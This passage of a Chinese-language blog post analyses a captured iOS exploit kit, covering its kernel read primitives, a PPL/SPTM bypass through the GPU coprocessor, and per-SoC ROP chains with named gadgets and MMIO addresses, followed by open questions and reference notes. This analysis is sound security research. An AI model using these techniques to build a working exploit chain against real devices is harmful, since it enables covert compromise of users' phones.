对于内核读取，他们有几种策略：通过 tfp0、通过 IOSurface（选择器 16）、通过管道缓冲区。最初，我不理解为什么他们甚至需要这些读取函数，因为他们可以使用映射原语将数据映射到用户态然后从那里读取，但 Alfie 正确地指出，为了读取 PPL/SPTM 保护的映射，他们不能映射它（因为那会导致内核崩溃），所以他们在这里提供这些原语是有道理的。根据版本（我假设还有沙箱），选择一个可用的原语。

### 3.6. PPL/SPTM 绕过（Rocket）

作为加载植入物前的最后一步，他们需要绕过 PPL（在现代手机上即 SPTM）。为此，他们获得 GFX（GPU）代码执行，击败该协处理器的 μPPL 实现，然后使用完整的 GFX 物理内存访问在 AP 上创建一个自引用页表项（PTE），他们可以用它来绕过 PPL/SPTM 写入保护内存。

#### 3.6.1. GFX

GFX 是 Apple Silicon 上的 GPU 协处理器，运行自己的固件（RTKit 的一个变体）。AP 与 GFX 的通信通过两个内核驱动程序完成：IOGPU（高级驱动程序），以及 AGXG（低级驱动程序），后者在每个 Apple Silicon 代际上都有所不同。通常协处理器位于所谓的设备地址解析表（DART）后面，这是一个 IOMMU，限制协处理器对物理内存的访问。AP PPL/SPTM 将管理 DART 配置以确保协处理器无法 DMA 到保护内存。然而，GFX 并不位于 DART 之后，这可能出于性能考量，因为它需要访问大量内存，并在不同任务/内存映射之间频繁上下文切换。Apple 决定通过 GFX PPL 实现（他们称之为 μPPL）来缓解此风险；μPPL 负责确保即便攻击者在 GFX 上获得代码执行，GFX 也无法访问受保护内存。漏洞利用套件的作者似乎意识到这使得 GFX 成为 PPL/SPTM 绕过的首选目标，因为关注它的人更少，而且它在所有绕过中都被使用。

#### 3.6.2. Rocket

在 iOS 17.4 中，有一个我将其与 Rocket 补丁关联的更改：GFX 的 `__arm_arch_resume_uat` 过去从内存加载 ttbr0/1 的原始值，现在不再这样做了。在该更改之前，当 GFX 从休眠中唤醒时，它会直接从内存加载根级页表的指针。这意味着如果攻击者能够控制内存，他们可以在唤醒时加载自己的假页表，允许他们绕过 μPPL，然后利用完整的物理内存访问在 AP 上创建自引用 PTE 以绕过 AP PPL/SPTM。

#### 3.6.3. 漏洞利用

设置自引用 PTE 条目的函数最初会在 `com.apple.iokit.IOGPUFamily`、`com.apple.AGXG` kext 和 GFX 固件上做大量的偏移查找。之后它尝试从 backboardd 窃取 IOGPU 端口（不确定为什么他们需要再次这样做，因为他们已经从 SpringBoard 有了一个）。如果他们能获取端口，他们将创建一个新的命令队列和两个共享内存对象。然后他们将在两个共享内存对象上提交命令缓冲区，跟踪内核中的指针链以找到它们的内核地址，然后使用物理映射原语将它们映射到其地址空间。但该函数也支持在没有窃取端口的情况下操作。一旦他们有了所有偏移和 IOGPU 设置，他们将创建 GFX 的假页表并准备自引用 AP PTE 的映射。

为此他们使用另一种原语：kalloc 他们不拥有但由内核拥有的内存的能力。根据 XNU 版本，他们要么将 `ipc_port_request_table` 增长到他们想要的大小然后从受害者端口中移除它，要么有两种不同的方法使用 mach 消息的后端缓冲区来分配他们的内存。他们需要这样做的原因是让 GFX 内存即使在他们的进程不再存在后也能保持活跃。

映射准备就绪后，他们将设置一条旨在 GFX 上执行的 ROP 链。根据 SoC，他们执行三个 ROP 链之一。从高层来看，所有 ROP 链都围绕使用受控休眠状态进入休眠，以便在唤醒时由于状态控制他们将重新获得代码执行，并且还使用完全受控的页表运行。一般来说，他们的 ROP 链将：恢复入口点（以避免再次执行 ROP 链），设置休眠数据结构使其在受控页表下重新获得代码执行，返回到常规执行并等待休眠或自己触发它。然后一旦从休眠中唤醒并使用假页表重新获得代码执行，他们将在 AP 上设置自引用 PTE，然后优雅地退出 ROP 以继续常规执行。

为了启动该链，他们将在 GFX 作业列表中插入一个仅包含单个 GPU 栅栏/戳记操作的作业。这给了他们一个 GFX 上的 32 位写入原语。通过这个 32 位写入，他们覆盖电源线程的线程状态指针指向自己的（他们覆盖字节 1-5 以允许用 32 位完全控制指针，除了最低字节，然后将他们的假对象对齐到与原始指针相同的最低字节）。这允许他们在电源线程再次被调度时获得代码执行。当他们拥有窃取的端口时，可以轻松使用外部方法向 GFX 提交作业（并修补数据结构以插入那个格式错误的栅栏操作）；而没有端口时，则将使用物理映射原语映射作业列表，并直接将作业插入其中。

#### 3.6.3.1. GFX ROP 链

（点击展开）
GFX ROP 链基于这个 gadget：它允许他们加载所有寄存器并通过将 `ELR_EL1` 设置为他们想要跳转的第一个地址并将 X30 设置为第二个地址来执行双跳。在实践中他们通过将 X30 设置回同一个 gadget 来获得另一次调用来进行链式操作。对于修改内存他们使用 `str x1, [x0, x2]; ret` gadget。

ROP 链存在三个不同版本。

对于 A13，在执行之前他们将（使用 AP 物理读写）修改 `rtk_crt_mmu_gxf_stack_size` 为 0x4028 而不是 0x4000 字节，使其与数据中的一些变量重叠，包括 μPPL 错误状态。然后在 ROP 链中他们将：恢复作业列表（如果漏洞利用没有窃取的 IOGPU 端口）、通过 genter 调用 μPPL 来重新映射休眠上下文（genter 命令 0x10）、用他们的第一个假休眠上下文覆盖指向休眠上下文的指针、恢复电源线程（他们用于劫持代码执行的）、恢复 `TPIDRRO_EL0` 的正确值并继续常规执行、然后在某个时刻 GFX 将进入休眠然后唤醒时加载第一个假休眠上下文（这将让他们重新获得代码执行）、在获得新上下文中的代码执行后他们将设置一个带有假页表的假休眠上下文、覆盖休眠上下文指针以指向假上下文、恢复 `TPIDRRO_EL0` 的正确值并继续常规执行、新的假上下文将使用命令 0x24 调用 genter（0x24 不是一个有效的 μPPL 命令，所以处理程序会将命令缓冲区指针写入数据段以便外部处理代码可以崩溃并提供调用作为上下文；因为他们覆盖了 `rtk_crt_mmu_gxf_stack_size`，栈目前与这些数据全局变量重叠，允许他们粉碎 x30，这将调用 `ldp x8, x0, [x28];mov x1, x20; mov x2, x21; blr x8` gadget；通过在 genter 调用之前将 x28 设置为他们控制的内存，他们现在在 μPPL 上下文中拥有代码执行）、这个 μPPL 下的最终 ROP 链将休眠上下文恢复为原始值、在 GFX 上创建一个假 PTE 条目、执行 `tlbi vmalle1is; dsb sy; isb; ret`、在 AP 上创建自引用 PTE、使用受控休眠上下文调用 `resume_uat` 以继续常规代码执行。

在 A14-A17 上他们将：恢复作业列表（如果漏洞利用没有窃取的 IOGPU 端口）（通过 `str x1, [x0, x2]; ret`）、恢复电源线程的线程状态、正常调用 `arm_arch_hibernate_uat` 来转储休眠状态、将假 ttbr1 页表层次结构插入休眠状态、将 @+0xD8（`TPIDRRO_EL0`）设置为电源线程，将 @+0xC8（SP）设置为下一个 ROP 链、通过向 `0xfffffc1100160008` 写入 `0x0` 来重置 L2C 错误状态、执行 `dsb sy; isb; ret`、向 `0xfffffc1100170000` 写入 `0xFFFFFFFF80000000` 以进入休眠、自旋、然后他们将在自己的 ROP 链中唤醒使用假页表、所以现在他们可以在 AP 上创建自引用 PTE、最后他们从 `TPIDRRO_EL0` 加载原始电源线程状态继续常规执行。

感谢 Plx 的推文，我们现在知道 `0xfffffc1100160008` 指向 GFX 的 L2C 错误状态，`0xfffffc1100170000` 指向 ASC 调试覆盖寄存器。我不确定为什么他们需要清除 L2C 错误状态或为什么他们在调试覆盖中写入第 31-63 位，但第 39 位是 `force_core_ret_reset`，所以我假设这是核心重置和加载休眠上下文所需要的。

此外，在 A14 上他们在恢复状态之前执行第二次 PTE 存储，通过用常规映射替换它来取消映射第二个 GFX MMIO 区域（`0xfffffc1100170000`）。我不完全知道为什么他们只在 A14 上需要这样做，但我怀疑他们希望 AP 不从该区域读取某些值然后可能崩溃。

我怀疑他们不能在 A14+ 上执行 A13 攻击的原因是更强的 CTRR 不再允许他们修改 `rtk_crt_mmu_gxf_stack_size`，因为它在 const 段中。

### 3.7. 之后

至此，他们已拥有完整的物理读写能力，并可加载植入物。我假设这是在 `0x80000` MachO 内部使用导出的 C2C 函数完成的，但这是我目前逆向的终点。将来我想更好地理解内核读写清理部分和 GFX 代码执行，然后可能研究 C2C 函数和植入物本身。为此，我还准备了下一节中的开放问题。

## 4. 开放问题

本节汇总了截至目前分析中尚未解决的所有问题。我可能会在一段时间后回来回答它们，然后更新这篇文章。

- 他们使用的是什么混淆器？JS 变量混淆替换生成的工作方式是否可以匹配到 Metasploit 的？
- `(0)[0]` JIT 屏障构造究竟是如何影响 JIT 编译器状态的？
- 是否存在一个版本中 obj 属性访问中的 `"uo"` 是正确代码生成所需要的？
- 我们能否验证 `gRWArray1` 索引 0 和 2 是用来防止 JIT 共同加载或向量优化加载的？
- 为什么在 targetObj 之后喷射 256 个对象——更少是否足够？
- 为什么将浮点数组 butterfly 指针重置为 targetObj 的值而不是原始值？
- C2C DOM 更新（状态 6）是否实际上被原生代码使用？
- 他们如何能够通过 `vm_object` 分配 ID 模式观察来预测内核分配器状态？
- 为什么升级到第二个 `vm_object` 作为物理映射原语？
- 当他们已经有映射原语时，为什么 IOGPU 64 位递减间接是必要的？
- GFX 休眠在 A14-A17 上究竟是如何被触发的？
- 为什么第二个 GFX MMIO 区域取消映射只在 A14 上需要？
- Sparrow 在哪里？
- Gruber 内核读写清理/升级函数的其余部分做了什么？
- C2C 函数向编排器导出了什么功能，编排器如何使用它们来加载植入物？

## 5. 参考

### 5.1. 什么是 PAC

指针认证码（PAC）是 ARMv8.3 及更高版本架构中实现的安全功能，提供针对前向边缘（防止 JOP）和后向边缘（防止 ROP）的控制流完整性（CFI）。PAC 通过向指针添加加密签名来工作，可以在解引用指针之前用于验证指针的完整性。这有助于防止攻击者操纵指针来执行任意代码或访问未授权内存。Apple 在 A12 及更高版本设备上发布了 PAC，因此在这些设备上攻击者需要在实现代码执行之前绕过 PAC。Brandon Azad 有一篇博客文章分析了初始实现，网上还有很多关于绕过的演讲。

### 5.2. 什么是 JITBox/JITCage

JITBox/JITCage 是 WebContent 内部的一个安全功能，试图防止攻击者使用 JIT 区域作为击败 CFI 的方式。关于它的公开文档很少，但我找到了 Synacktiv 的这个演示和 Luca 的一个演讲。Apple 基本上限制了可以在 JIT 区域内执行的汇编指令以及代码可以跳转到的位置（通过禁止未经认证的跳转和跳转到区域外的指令，对于认证跳转则限制对签名密钥的访问）。

### 5.3. 什么是 PPL/SPTM

旧设备上的页保护层（PPL）和新设备上的安全页表监视器（SPTM）负责保护系统免受已经拥有内核读写的攻击者的攻击。它通过获取对页表以及其他重要数据结构的控制并保持它们对内核只读来实现这一点，使得无法在不首先获取 PPL/SPTM 上下文内写入原语的情况下修改它们。关于它们的好博客文章可以在这里、这里和这里找到。

### 5.4. 什么是 pUAF

pUAF 这个术语最初由 felix-pb 在他的 kfd 文章中创造。与虚拟地址被重用的常规 UAF 不同，物理 UAF（pUAF）描述了一种场景，其中由于 vm 子系统内部的漏洞，支持映射的物理页被释放，而（虚拟）映射仍然存在。这意味着映射的虚拟地址仍然可以用于访问内存，但它现在将指向在这些物理页上分配的任何新数据。这是一个非常强大的原语，因为它允许攻击者简单地喷射他们希望修改的内核结构，检测它们出现在 pUAF 映射上，然后直接从用户态修改它们。

## 6. 结语

我希望你喜欢这篇阅读。感谢所有在捕获、分析、理解和校对方面帮助我的人！

如果你有任何问题或改进建议，你可以在 Twitter 上联系我或通过电子邮件。

下次见 ~lailo
